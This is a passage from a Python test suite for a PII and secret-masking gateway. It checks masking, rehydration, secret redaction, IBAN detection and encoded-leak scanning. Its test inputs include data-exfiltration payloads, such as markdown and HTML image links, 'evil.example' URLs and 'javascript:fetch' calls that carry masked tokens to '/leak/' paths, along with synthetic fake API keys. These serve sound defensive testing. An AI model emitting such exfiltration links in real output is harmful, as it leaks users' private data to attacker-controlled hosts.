                'ping = "Clara Vance"\nsrc = "Clara Vance"\nposter = "Clara Vance"\nsrcset = "Clara Vance"',
                0,
            ),
        ]

        for idx, (masked_text, expected_out, expected_blocks) in enumerate(cases):
            with self.subTest(mode="rehydrate", idx=idx, sample=masked_text):
                before = sess.rehydration_oracle_blocked_count
                actual = sess.rehydrate(masked_text)
                self.assertEqual(actual, expected_out)
                self.assertEqual(sess.rehydration_oracle_blocked_count - before, expected_blocks)

            with self.subTest(mode="1char_stream", idx=idx, sample=masked_text):
                streamed = "".join(sess.rehydrate_stream(list(masked_text)))
                self.assertEqual(streamed, expected_out)
                r1 = sess.new_stream_rehydrator()
                pieces = [r1.feed(ch) for ch in masked_text]
                pieces.append(r1.finish())
                self.assertEqual("".join(pieces), expected_out)
                self.assertEqual(r1.rehydration_oracle_blocked_count, expected_blocks)

    def test_rehydration_oracle_round3_orthogonal_html_and_ref_label_urls(self) -> None:
        sess, person_tok, email_tok, _org_tok = self._make_seeded_session()
        cases = [
            # 1. Orthogonal HTML tag state across md_target / md_ref / url sinks and HTML5 `<tag/...`
            (
                f'<img alt="[x](" src=")/leak/{email_tok}"> prose {person_tok}.',
                f'<img alt="[x](" src=")/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'<img alt="\n[id]: x" src="/leak/{email_tok}"> prose {person_tok}.',
                f'<img alt="\n[id]: x" src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'<img alt=[x](y) src="/leak/{email_tok}"> prose {person_tok}.',
                f'<img alt=[x](y) src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'<img a[x](y) src="/leak/{email_tok}"> prose {person_tok}.',
                f'<img a[x](y) src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'<img\n[id]: src = "/leak/{email_tok}"> prose {person_tok}.',
                f'<img\n[id]: src = "/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'<img data:x="1 y=\'" src="/leak/{email_tok}"> prose {person_tok}.',
                f'<img data:x="1 y=\'" src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'data:text/html,<img/alt="a" src="/leak/{email_tok}"> prose {person_tok}.',
                f'data:text/html,<img/alt="a" src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            (
                f'https://example.com/<img/alt=a src="/leak/{email_tok}"> prose {person_tok}.',
                f'https://example.com/<img/alt=a src="/leak/{email_tok}"> prose Clara Vance.',
                1,
            ),
            # Additional orthogonal resilience: outer md_target / url preserved across inner HTML tags
            (
                f'[click](https://evil.example/?a=<img src="x">&b={email_tok}) prose {person_tok}.',
                f'[click](https://evil.example/?a=<img src="x">&b={email_tok}) prose Clara Vance.',
                1,
            ),
            (
                f'https://evil.example/?a=<img/src="x">&b={email_tok} prose {person_tok}.',
                f'https://evil.example/?a=<img/src="x">&b={email_tok} prose Clara Vance.',
                1,
            ),
            (
                f'data:text/html,<img/alt="a"{email_tok} prose {person_tok}.',
                f'data:text/html,<img/alt="a"{email_tok} prose Clara Vance.',
                1,
            ),
            (
                f"<x y='a javascript:fetch('/leak/{email_tok}') prose {person_tok}.",
                f"<x y='a javascript:fetch('/leak/{email_tok}') prose Clara Vance.",
                1,
            ),
            # 2. Preserve md_ref_state == "in_label" across URLs inside reference labels
            (
                f"[foo https://a.b]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo https://a.b]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo\nhttps://a.b]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo\nhttps://a.b]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo mailto:a@b.example]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo mailto:a@b.example]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo (https://a.b)]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo (https://a.b)]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo //a.b/c]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo //a.b/c]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo https://a.b\nbar]: /leak/{email_tok}\nProse {person_tok}.",
                f"[foo https://a.b\nbar]: /leak/{email_tok}\nProse Clara Vance.",
                1,
            ),
            (
                f"[foo https://evil.tld/a]?e={email_tok} prose {person_tok}.",
                f"[foo https://evil.tld/a]?e={email_tok} prose Clara Vance.",
                1,
            ),
            (
                f"[foo https://a.b\n\nbar]: {person_tok}",
                "[foo https://a.b\n\nbar]: Clara Vance",
                0,
            ),
            # 3. Non-HTML code/prose assignments still rehydrate cleanly
            (
                f'data = "{person_tok}"\naction = "Call {person_tok}"\nSet data="{person_tok}".',
                'data = "Clara Vance"\naction = "Call Clara Vance"\nSet data="Clara Vance".',
                0,
            ),
            # 4. WHATWG single-slash/backslash special schemes & blob: block oracle leaks
            (
                f"Check https:/evil.example/?q={email_tok} and https:\\evil.example/?q={_org_tok} ok {person_tok}.",
                f"Check https:/evil.example/?q={email_tok} and https:\\evil.example/?q={_org_tok} ok Clara Vance.",
                2,
            ),
            (
                f"Check ftp:/evil.example/{email_tok} and wss:\\evil.example/{_org_tok} and blob:{email_tok} ok {person_tok}.",
                f"Check ftp:/evil.example/{email_tok} and wss:\\evil.example/{_org_tok} and blob:{email_tok} ok Clara Vance.",
                3,
            ),
        ]

        for idx, (masked_text, expected_out, expected_blocks) in enumerate(cases):
            with self.subTest(mode="rehydrate", idx=idx, sample=masked_text):
                before = sess.rehydration_oracle_blocked_count
                actual = sess.rehydrate(masked_text)
                self.assertEqual(actual, expected_out)
                self.assertEqual(sess.rehydration_oracle_blocked_count - before, expected_blocks)

            with self.subTest(mode="1char_stream", idx=idx, sample=masked_text):
                streamed = "".join(sess.rehydrate_stream(list(masked_text)))
                self.assertEqual(streamed, expected_out)
                r1 = sess.new_stream_rehydrator()
                pieces = [r1.feed(ch) for ch in masked_text]
                pieces.append(r1.finish())
                self.assertEqual("".join(pieces), expected_out)
                self.assertEqual(r1.rehydration_oracle_blocked_count, expected_blocks)

    def test_code_expression_non_secret_classifier_and_airlock_parity(self) -> None:
        """Shadow A/B regression: unquoted source-code expressions stay intact without weakening secret guards."""
        import ast
        import time
        from gateway.core.router import is_non_secret_code_expr

        # 1. Direct helper checks (strict preserve_code_syntax=False vs source-code preserve_code_syntax=True).
        code_only_exprs = [
            ("api_key", "os.environ.get(cfg.frontier_api_key_env)", "\n"),
            ("api_key", "config.resolve_api_key()", "\n"),
            ("api_key", "load_secret_key(api_key_file=key_file)", "\n"),
            ("api_key", "load_secret_key(api_key_file=Path(raw_kf).expanduser())", "\n"),
            ("api_key", "raw_key.strip()", "\n"),
            ("api_key", "_resolve_key(self._api_key", ","),
            ("matte_key", "hashlib.sha256((root", " "),
            ("ctx_token", "_BRIDGE_LOCAL_TEE_CTX.set(_bridge_local_tee_dispatch)", "\n"),
            ("cand_key", "str(cand_dir)", "\n"),
            ("roll_key", "str(roll.get(", '"'),
            ("raw_key", "plan.get(", '"'),
            ("raw_key", "ep.get(", '"'),
            ("client_secret", "installed.get(", '"'),
            ("refresh_token", "value.get(", '"'),
            ("refresh_token", "_exchange(", "\n"),
            ("alias_token", "token_map[", '"'),
            ("_by_key", "dict[tuple[str", ","),
            ("_by_key", "list[str]", " "),
            ("dir_key", "(st_dir.st_dev", ","),
            ("evicted_key", "(evicted_entry.msg_id", ","),
            ("api_key", "api_key", ")"),
            ("bearer_token", "bearer_token", ","),
            ('"client_secret"', "client_secret", "}"),
            ("refresh_token", "refresh_token", ","),
            ("password", "{_SYNTH_PASSWORD", "}"),
        ]
        for key_name, val, trailing in code_only_exprs:
            with self.subTest(expr=val, preserve=True):
                self.assertTrue(
                    is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=True),
                    f"Expected code expr allowed in code mode: {key_name}={val!r} (trail={trailing!r})",
                )
            with self.subTest(expr=val, preserve=False):
                self.assertFalse(
                    is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=False),
                    f"Expected code expr rejected in strict non-code mode: {key_name}={val!r}",
                )

        # Known code-root lookups & shell env interpolations remain allowed in BOTH modes.
        for key_name, val, trailing in (
            ("DB_PASSWORD", "os.environ.get(", '"'),
            ("DB_PASSWORD", "settings.db_password", "\n"),
            ("DB_PASSWORD", "config[", '"'),
            ("DB_PASSWORD", "$DB_PASSWORD", "\n"),
            ("DB_PASSWORD", "${DB_PASSWORD}", "\n"),
            ("DB_PASSWORD", "${DB_PASSWORD", "}"),
        ):
            self.assertTrue(is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=False))
            self.assertTrue(is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=True))

        # Adversarial bypasses MUST stay False even when preserve_code_syntax=True!
        fake_sk = "sk" + "-proj-SyntheticSecretValue1234567890"
        adversarial_exprs = [
            ("api_key", fake_sk, ""),
            ("api_key", f"os.environ.get({fake_sk})", ""),
            ("password", "password", ""),
            ("_password", "_password", ""),
            ("password", "str(", '"'),
            ("password", "String(", '"'),
            ("password", "Buffer(", '"'),
            ("password", "my_obj.get_pw(SuperSecret99!)", ""),
            ("DB_PASSWORD", "myPass(123456", ""),
            ("API_TOKEN", "secretTok(987654", ""),
            ("DB_PASSWORD", "myPass(word)123", ""),
            ("DB_PASSWORD", "Tr0ub4dor&a=3!Synth", ""),
            ("DB_PASSWORD", "abc12&x=999", ""),
            ("DB_PASSWORD", "secret_val(abc)", ""),
            ("DB_PASSWORD", "myPass()", ""),
            ("password", "{SuperSecret99!}", "}"),
            ("password", "{SuperSecret99!", "}"),
            ("password", "{_SYNTH_PASSWORD", ""),
            ("dir_key", "(st_dir.st_dev", ""),
            ("DB_PASSWORD", "myPass[word]", ""),
            ("DB_PASSWORD", "dict[123456]", ""),
            ("DB_PASSWORD", "foo(2026)", ""),
            # Round-1 P1-1: dotted invalid roots & provider secrets under code roots
            ("api_key", "settings.a.123", "\n"),
            ("api_key", "settings.a..b", "\n"),
            ("api_key", "settings.a..b(", '"'),
            ("api_key", "config." + "ghp_" + "1234567890abcdefghijklmnopqrstuvwxyz", "\n"),
            ("api_key", "config." + "sk_live_" + "1234567890abcdefghijklmnop", "\n"),
            ("api_key", "os." + "sk_live_" + "1234567890abcdefghijklmnop", "\n"),
            # Round-1 P1-2: mixed-case/CamelCase tokens, empty private calls, unclosed EOF/EOL, nested tuple kwargs
            ("password", "my.Pass(word)", "\n"),
            ("password", "foo.bar(MyRealSecretPassword)", "\n"),
            ("password", "_mySecret(val)", "\n"),
            ("password", "_myPass()", "\n"),
            ("password", "_secret()", "\n"),
            ("password", "_secret(", '"'),
            ("password", "str(MyRealSecretPassword123)", "\n"),
            ("password", "func(a=MyRealSecretPassword123)", "\n"),
            ("password", "my.Pass(RealPass123", ""),
            ("password", "my.Pass(RealPass123", "\n"),
            ("password", "_secret(MyRealSecret99", ""),
            ("password", "_secret(MyRealSecret99", "\n"),
            ("password", "a.b(c=MyRealSecret99", ""),
            ("password", "a.b(c=MyRealSecret99", "\n"),
            ("password", "a.b(c=my_real_secret_99", ""),
            ("password", "a.b(c=my_real_secret_99", "\n"),
            ("password", "{SuperSecret99", "}"),
            ("password", "dict[MyRealSecretPassword123]", "\n"),
            ("password", "(a.MyRealSecretPassword123", ","),
            ("password", "foo((a=b))", "\n"),
        ]
        for key_name, val, trailing in adversarial_exprs:
            with self.subTest(adversarial=val, trailing=trailing):
                self.assertFalse(
                    is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=True),
                    f"Adversarial value must NOT be classified as non-secret code expr: {key_name}={val!r}",
                )
                self.assertFalse(
                    is_non_secret_code_expr(key_name, val, trailing_char=trailing, preserve_code_syntax=False),
                )

        # Linear O(N) runtime check (zero ReDoS on pathological inputs).
        for big in (
            "a." * 4000 + "b(",
            "dict[" * 3000 + "str",
            "foo(" + "a," * 3000 + "!",
        ):
            t0 = time.perf_counter()
            is_non_secret_code_expr("api_key", big, trailing_char=",", preserve_code_syntax=True)
            self.assertLess((time.perf_counter() - t0) * 1000.0, 50.0)

        # 2. Full AirlockSession.mask(..., preserve_code_syntax=True) preserves all 14+ Python patterns
        #    without triggering same_turn_propagation corruption across unrelated lines.
        py_sample = (
            "def resolve_all(cfg, config, key_file, raw_kf, raw_key, self, root, cand_dir, "
            "roll, plan, ep, installed, value, token_map, st_dir, evicted_entry, "
            "api_key, bearer_token, client_secret, refresh_token, _SYNTH_PASSWORD):\n"
            "    api_key = os.environ.get(cfg.frontier_api_key_env)\n"
            "    api_key = config.resolve_api_key()\n"
            "    api_key = load_secret_key(api_key_file=key_file)\n"
            "    api_key = load_secret_key(api_key_file=Path(raw_kf).expanduser())\n"
            "    api_key = raw_key.strip()  # strip trailing whitespace\n"
            "    api_key = _resolve_key(self._api_key, self._api_key_file)\n"
            "    matte_key = hashlib.sha256((root / 'a').read_bytes())\n"
            "    ctx_token = _BRIDGE_LOCAL_TEE_CTX.set(_bridge_local_tee_dispatch)\n"
            "    cand_key = str(cand_dir)\n"
            '    roll_key = str(roll.get("id") or "")\n'
            '    old_tid = str(roll.get("oldThreadId") or "")\n'
            '    raw_key = plan.get("key")\n'
            '    raw_key = ep.get("api_key")\n'
            '    client_secret = installed.get("client_secret")\n'
            '    refresh_token = value.get("refresh_token")\n'
            '    other_val = value.get("status")\n'
            "    refresh_token = _exchange(\n"
            "        client_secret\n"
            "    )\n"
            '    alias_token = token_map["Alice"]\n'
            "    self._by_key: dict[tuple[str, str, int | None], str] = {}\n"
            "    cache: dict[tuple[str, str], str] = {}\n"
            "    dir_key = (st_dir.st_dev, st_dir.st_ino)\n"
            "    evicted_key = (evicted_entry.msg_id, evicted_entry.ts)\n"
            "    bearer_token_opt: str | None = None\n"
            "    invoke(api_key=api_key, bearer_token=bearer_token, refresh_token=refresh_token)\n"
            '    body = {"client_secret": client_secret}\n'
            '    note = f"debug password={_SYNTH_PASSWORD} ok"\n'
            '    marker = "a#b"; api_key = raw_key.strip()\n'
            "    return body, note, old_tid, other_val, cache, bearer_token_opt, marker\n"
        )
        sess_code = AirlockSession(
            "code-expr-ok",
            config=AirlockConfig(
                mode="typed_token",
                hard_redact_secrets=True,
                strict_outbound_leak_check=True,
                disabled_mask_labels=("PERSON", "ORG", "LOC", "DATE", "AMOUNT"),
            ),
        )
        res_code = sess_code.mask(py_sample, preserve_code_syntax=True)
        self.assertEqual(res_code.entity_counts.get("SECRET", 0), 0)
        self.assertEqual(res_code.masked_text, py_sample)
        ast.parse(res_code.masked_text)

        # 3. Quoted secrets, provider secrets in calls, comment-line bypasses, and adversarial
        #    unquoted secrets MUST STILL be redacted even when preserve_code_syntax=True!
        fake_ghp = "ghp_" + "1234567890abcdefghijklmnopqrstuvwxyz"
        fake_stripe = "sk_live_" + "1234567890abcdefghijklmnop"
        must_redact_in_code = [
            ('api_key = "my_real_secret_123"', "my_real_secret_123"),
            ('password = "RealSecret123!"', "RealSecret123!"),
            ('password = "config.resolve_api_key()"', "config.resolve_api_key()"),
            ('DB_PASSWORD = "api_key"', '"api_key"'),
            (f'api_key = os.getenv("{fake_sk}")', fake_sk),
            (f'password = String("{fake_sk}")', fake_sk),
            (f"api_key = config.{fake_ghp}", fake_ghp),
            (f"api_key = config.{fake_stripe}", fake_stripe),
            (f"api_key = os.{fake_stripe}", fake_stripe),
            ("api_key = settings.a.123", "settings.a.123"),
            ("api_key = settings.a..b", "settings.a..b"),
            ('api_key = settings.a..b("x")', "settings.a..b("),
            ("DB_PASSWORD=myPass(123456", "myPass(123456"),
            ("password=my_obj.get_pw(SuperSecret99!)", "my_obj.get_pw(SuperSecret99!)"),
            ("password = my.Pass(word)", "my.Pass(word)"),
            ("password = foo.bar(MyRealSecretPassword)", "MyRealSecretPassword"),
            ("password = _mySecret(val)", "_mySecret(val)"),
            ("password = _myPass()", "_myPass()"),
            ("password = _secret()", "_secret()"),
            ("password = str(MyRealSecretPassword123)", "MyRealSecretPassword123"),
            ("password = func(a=MyRealSecretPassword123)", "MyRealSecretPassword123"),
            ("password = my.Pass(RealPass123", "RealPass123"),
            ("password = my.Pass(RealPass123\n", "RealPass123"),
            ("password = _secret(MyRealSecret99", "MyRealSecret99"),
            ("password = _secret(MyRealSecret99\n", "MyRealSecret99"),
            ("password = a.b(c=MyRealSecret99", "MyRealSecret99"),
            ("password = a.b(c=MyRealSecret99\n", "MyRealSecret99"),
            ("password = a.b(c=my_real_secret_99", "my_real_secret_99"),
            ("password = a.b(c=my_real_secret_99\n", "my_real_secret_99"),
            ("password={SuperSecret99}", "SuperSecret99"),
            ("password = dict[MyRealSecretPassword123]", "MyRealSecretPassword123"),
            ("password = (a.MyRealSecretPassword123, b)", "MyRealSecretPassword123"),
            ("password = foo((a=b))", "foo((a=b))"),
            ("DB_PASSWORD=Tr0ub4dor&a=3!Synth", "Tr0ub4dor&a=3!Synth"),
            ("password={SuperSecret99!}", "SuperSecret99!"),
            ("password=password", "password=password"),
            ("password=AbCdEf", "AbCdEf"),
            ("DB_PASSWORD = secret_val(abc)", "secret_val(abc)"),
            ("DB_PASSWORD = myPass()", "myPass()"),
            ("# api_key = obj.get(my_secret)", "obj.get(my_secret)"),
            ("// api_key = obj.get(my_secret)", "obj.get(my_secret)"),
            ("x = 1  # api_key = obj.get(my_secret)", "obj.get(my_secret)"),
        ]
        for idx, (sample, forbidden_substr) in enumerate(must_redact_in_code):
            with self.subTest(must_redact=sample):
                s_adv = AirlockSession(
                    f"code-adv-{idx}",
                    config=AirlockConfig(
                        mode="typed_token",
                        hard_redact_secrets=True,
                        preserve_code_syntax=True,
                        strict_outbound_leak_check=True,
                    ),
                )
                r_adv = s_adv.mask(sample)
                self.assertIn("[SECRET_REDACTED]", r_adv.masked_text)
                self.assertNotIn(forbidden_substr, r_adv.masked_text)
                with self.assertRaises(AirlockSecurityError):
                    s_adv.verify_no_outbound_leaks(sample)

        # 4. P1-1 & P2-1 cross-module parity across AirlockSession(strict), hard_redact_mirror_text,
        #    vault_gate, vision_reader, web_search, encoded_scanner, and redactor!
        import base64
        from gateway.core.encoded_scanner import scan_encoded_secrets
        from gateway.core.masked_mirror import hard_redact_mirror_text
        from gateway.core.airlock import _classify_airlock_security_reason, hard_redact_irreversible
        from gateway.core.vision_reader import hard_scrub_extracted_text
        from gateway.core.web_search import minimize_search_query
        from gateway.redactor import redact_pii_and_secrets

        p1_1_samples = [
            (f"api_key = config.{fake_ghp}", fake_ghp),
            (f"api_key = config.{fake_stripe}", fake_stripe),
            (f"api_key = os.{fake_stripe}", fake_stripe),
            ("api_key = settings.a.123", "settings.a.123"),
            ("api_key = settings.a..b", "settings.a..b"),
            ('api_key = settings.a..b("x")', "settings.a..b("),
            ("password = AbCdEf", "AbCdEf"),
        ]
        for idx, (sample, raw_frag) in enumerate(p1_1_samples):
            with self.subTest(cross_module_redact=sample):
                s_strict = AirlockSession(
                    f"p1-1-strict-{idx}",
                    config=AirlockConfig(
                        mode="typed_token",
                        hard_redact_secrets=True,
                        strict_outbound_leak_check=True,
                    ),
                )
                r_strict = s_strict.mask(sample)
                self.assertIn("[SECRET_REDACTED]", r_strict.masked_text)
                self.assertNotIn(raw_frag, r_strict.masked_text)

                mir_out, _ = hard_redact_mirror_text(sample, preserve_code_syntax=False)
                self.assertIn("[SECRET_REDACTED]", mir_out)
                self.assertNotIn(raw_frag, mir_out)

                red_out = redact_pii_and_secrets(sample, preserve_code_syntax=False)
                self.assertIn("[SECRET_REDACTED]", red_out)
                self.assertNotIn(raw_frag, red_out)

                vg_out, vg_cnt = hard_redact_irreversible(sample)
                self.assertNotIn(raw_frag, vg_out)
                self.assertGreaterEqual(vg_cnt.get("SECRET", 0), 1)
                self.assertEqual(
                    _classify_airlock_security_reason(AirlockSecurityError("generic"), sample),
                    "secret",
                )

                vr_out, vr_cnt = hard_scrub_extracted_text(sample)
                self.assertNotIn(raw_frag, vr_out)
                self.assertGreaterEqual(vr_cnt.get("SECRET", 0), 1)

                ws_res = minimize_search_query(f"debug {sample} error")
                self.assertNotIn(raw_frag, ws_res.minimized_query)
                self.assertGreaterEqual(ws_res.stripped_categories.get("SECRET", 0), 1)

                b64_payload = base64.b64encode(sample.encode("utf-8")).decode("ascii")
                self.assertTrue(
                    scan_encoded_secrets(f"blob={b64_payload}"),
                    f"encoded_scanner missed base64-encoded {sample!r}",
                )

        # Safe non-secret code expressions in non-code mode stay preserved across all modules!
        for safe_sample in (
            "{DB_PASSWORD: ${DB_PASSWORD}}",
            'DB_PASSWORD = os.environ.get("DB_PASSWORD")',
            "DB_PASSWORD = settings.db_password",
        ):
            with self.subTest(cross_module_safe=safe_sample):
                vg_safe, vg_cnt = hard_redact_irreversible(safe_sample)
                self.assertEqual(vg_safe, safe_sample)
                self.assertEqual(vg_cnt.get("SECRET", 0), 0)
                self.assertEqual(
                    _classify_airlock_security_reason(AirlockSecurityError("generic"), safe_sample),
                    "entity_leak",
                )
                vr_safe, vr_cnt = hard_scrub_extracted_text(safe_sample)
                self.assertEqual(vr_safe, safe_sample)
                self.assertEqual(vr_cnt.get("SECRET", 0), 0)
                ws_safe_r = minimize_search_query(f"example {safe_sample} template")
                self.assertEqual(ws_safe_r.stripped_categories.get("SECRET", 0), 0)
                b64_safe = base64.b64encode(safe_sample.encode("utf-8")).decode("ascii")
                self.assertEqual(scan_encoded_secrets(f"blob={b64_safe}"), [])

    def test_unspaced_lowercase_ibans_masked_and_lowercase_hex_hashes_ignored(self) -> None:
        import base64

        from gateway.core import airlock as airlock_mod
        from gateway.core.encoded_scanner import redact_encoded_secrets, scan_encoded_secrets
        from gateway.core.masked_mirror import hard_redact_mirror_text
        from gateway.core.router import is_valid_iban

        # Verify shared hard-floor helpers are exported in airlock.__all__.
        for sym in (
            "has_local_path",
            "matches_secret_when_unquoted",
            "redact_hard_floor_financial_and_ids",
            "redact_local_paths",
            "redact_unquoted_local_paths",
        ):
            self.assertIn(sym, airlock_mod.__all__)

        lowercase_ibans = (
            "de89370400440532013000",
            "be68539007547034",
            "ee382200221020145685",
            "ae070331234567890123456",
            "ba391290079401028494",
            "ad1200012030200359100100",
        )
        for idx, iban in enumerate(lowercase_ibans):
            with self.subTest(lowercase_iban=iban):
                self.assertTrue(is_valid_iban(iban))
                sess = AirlockSession(
                    f"lc-iban-tok-{idx}",
                    config=AirlockConfig(mode="typed_token", strict_outbound_leak_check=True),
                )
                res = sess.mask(f"Transfer to {iban} immediately.")
                self.assertNotIn(iban, res.masked_text)
                self.assertEqual(res.entity_counts.get("IBAN"), 1)
                self.assertEqual({sp.text: sp.label for sp in res.spans}.get(iban), "IBAN")

                sess_strip = AirlockSession(
                    f"lc-iban-strip-{idx}",
                    config=AirlockConfig(
                        mode="typed_token",
                        permanent_strip_labels=("IBAN",),
                        strict_outbound_leak_check=True,
                    ),
                )
                res_strip = sess_strip.mask(f"Transfer to {iban} immediately.")
                self.assertEqual(res_strip.masked_text, "Transfer to [IBAN_REDACTED] immediately.")

                counts: dict[str, int] = {}
                hf_out = airlock_mod.redact_hard_floor_financial_and_ids(f"Pay {iban}.", counts)
                self.assertEqual(hf_out, "Pay [IBAN_REDACTED].")
                self.assertEqual(counts.get("IBAN"), 1)

                mir_out, mir_counts = hard_redact_mirror_text(
                    f"Transfer to {iban} immediately.",
                    preserve_code_syntax=False,
                )
                self.assertEqual(mir_out, "Transfer to [IBAN_REDACTED] immediately.")
                self.assertEqual(mir_counts.get("IBAN"), 1)

                for p_idx, payload in enumerate((iban, f"Transfer to {iban} immediately.")):
                    b64_payload = base64.b64encode(payload.encode("utf-8")).decode("ascii")
                    b64_text = f"blob={b64_payload}"
                    hits = scan_encoded_secrets(b64_text)
                    self.assertEqual(len(hits), 1)
                    self.assertEqual(hits[0].matched_category, "iban")
                    self.assertEqual(redact_encoded_secrets(b64_text), "blob=[SECRET_REDACTED]")

                    sess_b64 = AirlockSession(
                        f"lc-iban-b64-{idx}-{p_idx}",
                        config=AirlockConfig(
                            mode="typed_token",
                            hard_redact_secrets=True,
                            strict_outbound_leak_check=True,
                        ),
                    )
                    res_b64 = sess_b64.mask(b64_text)
                    self.assertNotIn(b64_payload, res_b64.masked_text)
                    self.assertIn("[SECRET_REDACTED]", res_b64.masked_text)
                    self.assertGreaterEqual(res_b64.entity_counts.get("SECRET", 0), 1)

        hex_hashes = (
            "de89deadbeef1234567890",
            "de92deadbeef1234567890",
        )
        for idx, digest in enumerate(hex_hashes):
            with self.subTest(hex_hash=digest):
                self.assertFalse(is_valid_iban(digest))
                sess = AirlockSession(
                    f"hex-hash-{idx}",
                    config=AirlockConfig(mode="typed_token", strict_outbound_leak_check=True),
                )
                raw = f"Commit hash {digest} verified."
                res = sess.mask(raw)
                self.assertEqual(res.masked_text, raw)
                self.assertEqual(res.entity_counts.get("IBAN", 0), 0)

                mir_hex_out, mir_hex_counts = hard_redact_mirror_text(
                    raw,
                    preserve_code_syntax=False,
                )
                self.assertEqual(mir_hex_out, raw)
                self.assertEqual(mir_hex_counts.get("IBAN", 0), 0)

                for p_idx, payload in enumerate((digest, raw)):
                    b64_hex = base64.b64encode(payload.encode("utf-8")).decode("ascii")
                    b64_hex_text = f"blob={b64_hex}"
                    self.assertEqual(scan_encoded_secrets(b64_hex_text), [])
                    self.assertEqual(redact_encoded_secrets(b64_hex_text), b64_hex_text)

                    sess_b64_hex = AirlockSession(
                        f"hex-hash-b64-{idx}-{p_idx}",
                        config=AirlockConfig(
                            mode="typed_token",
                            hard_redact_secrets=True,
                            strict_outbound_leak_check=True,
                        ),
                    )
                    res_b64_hex = sess_b64_hex.mask(b64_hex_text)
                    self.assertEqual(res_b64_hex.masked_text, b64_hex_text)
                    self.assertEqual(res_b64_hex.entity_counts.get("SECRET", 0), 0)
                    self.assertEqual(res_b64_hex.entity_counts.get("IBAN", 0), 0)

                    mir_b64_hex_out, mir_b64_hex_counts = hard_redact_mirror_text(
                        b64_hex_text,
                        preserve_code_syntax=False,
                    )
                    self.assertEqual(mir_b64_hex_out, b64_hex_text)
                    self.assertEqual(mir_b64_hex_counts, {})

    def test_encoded_known_pii_cache_zero_staleness_mid_session_and_thread_safety(self) -> None:
        import base64
        import concurrent.futures
        import urllib.parse

        session = AirlockSession(
            "sess-cache-zero-staleness",
            config=AirlockConfig(mode="typed_token", strict_outbound_leak_check=True),
        )
        # Turn 1 populates vault and warms the cached base KnownPiiIndex.
        t1 = session.mask("Patient: Clara Vance arrived on time.")
        self.assertNotIn("Clara Vance", t1.masked_text)
        session.mask("Routine follow-up without any new entities.")

        # Mid-session: add new mixed-case & non-ASCII entities via mask() AND direct vault insertion.
        t2 = session.mask("Contact: Renée Müller approved the memo.")
        self.assertNotIn("Renée Müller", t2.masked_text)
        self.assertIn("Renée Müller", session.vault.real_to_mask)
        session.vault.get_or_create("Zürich Analytics", "ORG")
        session.vault.get_or_create("AcmeCorp", "ORG")

        # Next mask() and verify_no_outbound_leaks() MUST immediately catch Base64, hex, and percent-encoded URLs.
        b64_renee = base64.b64encode("note for RENÉE MÜLLER".encode("utf-8")).decode("ascii")
        hex_zurich = "vendor zürich analytics".encode("utf-8").hex()
        b64_zurich = base64.b64encode("ZÜRICH ANALYTICS".encode("utf-8")).decode("ascii")
        pct_url_zurich = f"https://example.com/export?q={urllib.parse.quote(b64_zurich, safe='')}"

        for label, payload in (
            ("b64_unicode_mixed_case", f"Ref: {b64_renee}"),
            ("hex_unicode", f"Dump: {hex_zurich}"),
            ("pct_url_unicode", f"Link: {pct_url_zurich}"),
        ):
            with self.subTest(mid_session_catch=label):
                res = session.mask(payload)
                self.assertNotIn(b64_renee, res.masked_text)
                self.assertNotIn(hex_zurich, res.masked_text)
                self.assertNotIn(urllib.parse.quote(b64_zurich, safe=""), res.masked_text)
                with self.assertRaises(AirlockSecurityError):
                    session.verify_no_outbound_leaks(payload)

        # Word-boundary non-match: 6+ char vaulted entity inside a larger identifier must NOT false-positive.
        b64_nonmatch = base64.b64encode(b"prefixAcmeCorpsuffix").decode("ascii")
        res_nonmatch = session.mask(f"Token: {b64_nonmatch}")
        self.assertEqual(res_nonmatch.masked_text, f"Token: {b64_nonmatch}")

        # Removing a vaulted mask invalidates the cached base index immediately.
        acme_mask = session.vault.lookup_mask("AcmeCorp")
        self.assertIsNotNone(acme_mask)
        hex_acme = b"AcmeCorp".hex()
        with self.assertRaises(AirlockSecurityError):
            session.verify_no_outbound_leaks(f"Ref: {hex_acme}")
        session.vault.remove_masks([acme_mask or ""])
        self.assertEqual(session.mask(f"Ref: {hex_acme}").masked_text, f"Ref: {hex_acme}")

        # Parallel thread-safety under concurrent mask(), verify_no_outbound_leaks(), and vault additions.
        def _worker(idx: int) -> None:
            ent = f"ParallelOrg{idx:03d} GmbH"
            session.vault.get_or_create(ent, "ORG")
            b64_ent = base64.b64encode(ent.encode("utf-8")).decode("ascii")
            out = session.mask(f"Worker {idx} blob: {b64_ent} https://example.com/item/{idx}?a=1")
            self.assertNotIn(b64_ent, out.masked_text)
            with self.assertRaises(AirlockSecurityError):
                session.verify_no_outbound_leaks(f"Raw leak {b64_ent}")

        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
            futures = [pool.submit(_worker, i) for i in range(24)]
            for fut in futures:
                fut.result()

    def test_performance_3000_vaulted_entries_25_urls_no_re_compile_storm(self) -> None:
        import base64
        import re
        import time
        from unittest import mock

        session = AirlockSession(
            "sess-perf-3000-vault",
            config=AirlockConfig(mode="typed_token", strict_outbound_leak_check=True),
        )
        for i in range(3000):
            session.vault.get_or_create(
                f"EntityName{i:04d} Corp",
